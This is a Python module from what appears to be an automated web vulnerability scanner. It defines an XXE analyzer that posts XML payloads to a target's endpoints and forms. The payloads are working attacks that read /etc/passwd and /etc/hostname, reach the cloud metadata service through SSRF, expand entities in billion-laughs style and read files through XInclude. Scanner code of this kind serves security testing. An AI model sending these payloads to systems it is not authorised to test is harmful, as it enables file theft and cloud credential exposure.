"""XXE (XML External Entity) Analyzer — tests for XML parsing vulnerabilities."""

from agents.analyzers.base_analyzer import BaseAnalyzer


class XXEAnalyzer(BaseAnalyzer):
    name = "XXE"
    category = "XXE"

    async def analyze(self, attack_surface, state, scan_id, target_url, email):
        client = await self.get_client()
        test_results = []

        xxe_payloads = [
            # Basic XXE — /etc/passwd
            (
                '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>',
                ["root:x:0", "root:*:0", "daemon:"],
                "Basic XXE file read",
            ),
            # XXE via parameter entity
            (
                '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/hostname">%xxe;]><root>test</root>',
                [],
                "Parameter entity XXE",
            ),
            # XXE SSRF
            (
                '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>',
                ["ami-id", "instance-id"],
                "XXE SSRF to cloud metadata",
            ),
            # Billion laughs (DoS detection — small version)
            (
                '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;"><!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;">]><root>&lol3;</root>',
                ["lol"],
                "Billion laughs (limited)",
            ),
            # XInclude
            (
                '<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>',
                ["root:x:0"],
                "XInclude file read",
            ),
        ]

        # Find endpoints that might accept XML
        xml_endpoints = []
        for ep in attack_surface.endpoints:
            path = ep.get("path", "")
            if any(w in path.lower() for w in ["xml", "soap", "wsdl", "rss", "feed", "import", "upload", "parse"]):
                xml_endpoints.append(path)

        for route in attack_surface.api_routes:
            path = route.get("path", "")
            method = route.get("method", "GET").upper()
            if method in ("POST", "PUT"):
                xml_endpoints.append(path)

        # Also test all POST form actions
        for form in attack_surface.forms:
            action = form.get("action", "")
            if action:
                xml_endpoints.append(action)

        xml_endpoints = list(set(xml_endpoints))[:20]

        try:
            for path in xml_endpoints:
                full_url = self.build_url(target_url, path)

                for xml_payload, indicators, desc in xxe_payloads:
                    await self.emit_attempt(scan_id, path, "POST", "XXE", desc)

                    # Try with XML content type
                    resp = await self.safe_post(client, full_url,
                        content=xml_payload,
                        headers={
                            "Content-Type": "application/xml",
                            "User-Agent": "Mozilla/5.0 Phantom/1.0",
                        })

                    if not resp:
                        # Also try text/xml
                        resp = await self.safe_post(client, full_url,
                            content=xml_payload,
                            headers={
                                "Content-Type": "text/xml",
                                "User-Agent": "Mozilla/5.0 Phantom/1.0",
                            })

                    if not resp:
                        continue

                    body = resp.text.lower()
                    test_results.append({
                        "endpoint": path, "method": "POST",
                        "payload": desc,
                        "status": resp.status_code,
                        "body_snippet": body[:500],
                        "content_type": resp.headers.get("content-type", ""),
                    })

                    if indicators and any(ind.lower() in body for ind in indicators):
                        severity = "critical"
                        if "metadata" in desc.lower():
                            vuln_type = "XXE (SSRF to Cloud Metadata)"
                        else:
                            vuln_type = "XML External Entity Injection"

                        matched = [ind for ind in indicators if ind.lower() in body]
                        await self.add_finding(state,
                            vuln_type, severity, path, "POST", desc,
                            f"XXE payload processed — found [{', '.join(matched)}] in response",
                            "CWE-611", email)
                        break

                    # Check for XML parsing errors (info disclosure)
                    xml_errors = ["xml parsing error", "saxparseexception", "xmlparsererror",
                                  "invalid xml", "not well-formed", "premature end"]
                    if any(err in body for err in xml_errors):
                        test_results[-1]["note"] = "XML parser error — endpoint processes XML"

            await self.claude_analyze(scan_id, test_results, state, email)
        finally:
            await self.close_client()
